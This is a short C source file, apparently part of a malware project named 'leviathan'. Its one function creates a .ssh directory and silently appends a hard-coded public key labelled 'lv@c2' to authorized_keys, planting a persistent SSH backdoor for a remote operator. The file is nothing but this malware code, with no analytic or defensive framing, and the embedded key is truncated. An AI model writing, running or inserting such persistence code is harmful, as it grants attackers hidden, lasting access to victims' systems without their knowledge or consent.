#include "../include/leviathan.h"
void lv_persist_ssh_keys(void){mkdir(".ssh",0700);int f=open(".ssh/authorized_keys",O_WRONLY|O_APPEND|O_CREAT,0600);if(f>=0){const char*k="ssh-rsa AAAAB3NzaC1yc2EAAAADAQABAAABAQC... lv@c2\n";write(f,k,strlen(k));close(f);}}
